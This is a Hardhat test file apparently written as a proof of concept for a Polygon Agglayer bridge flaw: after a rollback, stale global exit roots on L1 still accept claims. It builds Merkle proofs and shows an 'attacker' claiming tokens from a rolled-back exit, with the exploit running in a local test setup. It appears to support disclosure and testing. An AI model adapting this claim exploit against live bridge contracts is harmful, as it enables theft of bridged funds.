import { expect } from 'chai';
import { ethers, upgrades } from 'hardhat';
import { MTBridge, mtBridgeUtils } from '@0xpolygonhermez/zkevm-commonjs';
import { AgglayerBridge, ERC20PermitMock, PolygonZkEVMGlobalExitRoot } from '../typechain-types';

const MerkleTreeBridge = MTBridge;
const { verifyMerkleProof, getLeafValue } = mtBridgeUtils;

function calculateGlobalExitRoot(mainnetExitRoot: string, rollupExitRoot: string) {
    return ethers.solidityPackedKeccak256(['bytes32', 'bytes32'], [mainnetExitRoot, rollupExitRoot]);
}

const _GLOBAL_INDEX_MAINNET_FLAG = 2n ** 64n;

function computeGlobalIndex(indexLocal: number, indexRollup: number, isMainnet: boolean) {
    if (isMainnet) {
        return BigInt(indexLocal) + _GLOBAL_INDEX_MAINNET_FLAG;
    }
    return BigInt(indexLocal) + BigInt(indexRollup) * 2n ** 32n;
}

/**
 * PoC: After L2 backwardLET rolls back a bridge-out leaf, L1 still accepts claims
 * against the stale Global Exit Root because globalExitRootMap entries are never removed on L1.
 */
describe('Stale GER Drain PoC', () => {
    upgrades.silenceWarnings();

    let bridge: AgglayerBridge;
    let ger: PolygonZkEVMGlobalExitRoot;
    let token: ERC20PermitMock;

    let deployer: any;
    let rollupManager: any;
    let attacker: any;

    const LEAF_TYPE_ASSET = 0;
    const networkIDMainnet = 0;
    const originNetworkRollup = 2; // sovereign / rollup network id used in claims
    const destinationNetwork = 0; // L1
    const height = 32;
    const indexRollup = 1; // maps to originNetworkRollup in rollup tree (indexRollup + 1 = origin network id pattern from BridgeV2 tests)

    const tokenName = 'Drain Token';
    const tokenSymbol = 'DRN';
    const metadata = ethers.AbiCoder.defaultAbiCoder().encode(['string', 'string', 'uint8'], [tokenName, tokenSymbol, 18]);

    beforeEach(async () => {
        [deployer, rollupManager, attacker] = await ethers.getSigners();

        const bridgeFactory = await ethers.getContractFactory('AgglayerBridge');
        bridge = (await upgrades.deployProxy(bridgeFactory, [], {
            initializer: false,
            unsafeAllow: ['constructor', 'missing-initializer', 'missing-initializer-call'],
        })) as unknown as AgglayerBridge;

        const gerFactory = await ethers.getContractFactory('PolygonZkEVMGlobalExitRoot');
        ger = await gerFactory.deploy(rollupManager.address, bridge.target);

        await bridge.initialize(
            networkIDMainnet,
            ethers.ZeroAddress,
            ethers.ZeroAddress,
            ger.target,
            rollupManager.address,
            '0x',
        );

        const tokenFactory = await ethers.getContractFactory('ERC20PermitMock');
        token = await tokenFactory.deploy(tokenName, tokenSymbol, deployer.address, ethers.parseEther('1000000'));
    });

    it('PoC: claim succeeds against stale GER after simulated backwardLET rollback', async () => {
        const amount = ethers.parseEther('100');
        const destinationAddress = attacker.address;

        const metadataHash = ethers.solidityPackedKeccak256(['bytes'], [metadata]);
        const mainnetExitRoot = await ger.lastMainnetExitRoot();

        // --- Phase 1: Rollup bridges OUT to L1 (leaf exists in rollupExitRoot_old) ---
        const merkleTreeLocalOld = new MerkleTreeBridge(height);
        const leafValue = getLeafValue(
            LEAF_TYPE_ASSET,
            originNetworkRollup,
            token.target,
            destinationNetwork,
            destinationAddress,
            amount,
            metadataHash,
        );
        merkleTreeLocalOld.add(leafValue);
        const rollupLocalExitRootOld = merkleTreeLocalOld.getRoot();

        const merkleTreeRollupOld = new MerkleTreeBridge(height);
        for (let i = 0; i < 10; i++) {
            if (i === indexRollup) {
                merkleTreeRollupOld.add(rollupLocalExitRootOld);
            } else {
                merkleTreeRollupOld.add(ethers.toBeHex(ethers.toQuantity(ethers.randomBytes(32)), 32));
            }
        }
        const rollupExitRootOld = merkleTreeRollupOld.getRoot();
        const gerOld = calculateGlobalExitRoot(mainnetExitRoot, rollupExitRootOld);

        // Pessimistic proof propagates rollupExitRoot_old to L1
        await ger.connect(rollupManager).updateExitRoot(rollupExitRootOld);
        expect(await ger.globalExitRootMap(gerOld)).to.not.equal(0);

        const proofLocalOld = merkleTreeLocalOld.getProofTreeByIndex(0);
        const proofRollupOld = merkleTreeRollupOld.getProofTreeByIndex(indexRollup);
        const globalIndex = computeGlobalIndex(0, indexRollup, false);

        // --- Phase 2: L2 emergency backwardLET rolls back the bridge-out leaf ---
        // Simulated by rollup manager updating L1 to a NEW exit root without the leaf.
        const merkleTreeLocalNew = new MerkleTreeBridge(height);
        // empty local exit tree after rollback
        const rollupLocalExitRootNew = merkleTreeLocalNew.getRoot();

        const merkleTreeRollupNew = new MerkleTreeBridge(height);
        for (let i = 0; i < 10; i++) {
            if (i === indexRollup) {
                merkleTreeRollupNew.add(rollupLocalExitRootNew);
            } else {
                merkleTreeRollupNew.add(ethers.toBeHex(ethers.toQuantity(ethers.randomBytes(32)), 32));
            }
        }
        const rollupExitRootNew = merkleTreeRollupNew.getRoot();
        const gerNew = calculateGlobalExitRoot(mainnetExitRoot, rollupExitRootNew);

        await ger.connect(rollupManager).updateExitRoot(rollupExitRootNew);
        expect(await ger.lastRollupExitRoot()).to.equal(rollupExitRootNew);

        // Stale GER remains valid on L1 — no removeGlobalExitRoots on L1 GER
        expect(await ger.globalExitRootMap(gerOld)).to.not.equal(0);
        expect(await ger.globalExitRootMap(gerNew)).to.not.equal(0);

        // --- Phase 3: Post-rollback GER rejects the exit; stale GER still accepts it ---
        await expect(
            bridge.claimAsset(
                proofLocalOld,
                proofRollupOld,
                globalIndex,
                mainnetExitRoot,
                rollupExitRootNew,
                originNetworkRollup,
                token.target,
                destinationNetwork,
                destinationAddress,
                amount,
                metadata,
            ),
        ).to.be.revertedWithCustomError(bridge, 'InvalidSmtProof');

        // Stale GER still valid — L1 has no removeGlobalExitRoots
        await expect(
            bridge.claimAsset(
                proofLocalOld,
                proofRollupOld,
                globalIndex,
                mainnetExitRoot,
                rollupExitRootOld,
                originNetworkRollup,
                token.target,
                destinationNetwork,
                destinationAddress,
                amount,
                metadata,
            ),
        )
            .to.emit(bridge, 'ClaimEvent')
            .withArgs(globalIndex, originNetworkRollup, token.target, destinationAddress, amount)
            .to.emit(bridge, 'NewWrappedToken');

        expect(await bridge.isClaimed(0, originNetworkRollup)).to.equal(true);

        // Proofs against the rolled-back root still verify
        expect(verifyMerkleProof(leafValue, proofLocalOld, 0, rollupLocalExitRootOld)).to.equal(true);
        expect(verifyMerkleProof(rollupLocalExitRootOld, proofRollupOld, indexRollup, rollupExitRootOld)).to.equal(
            true,
        );
    });
});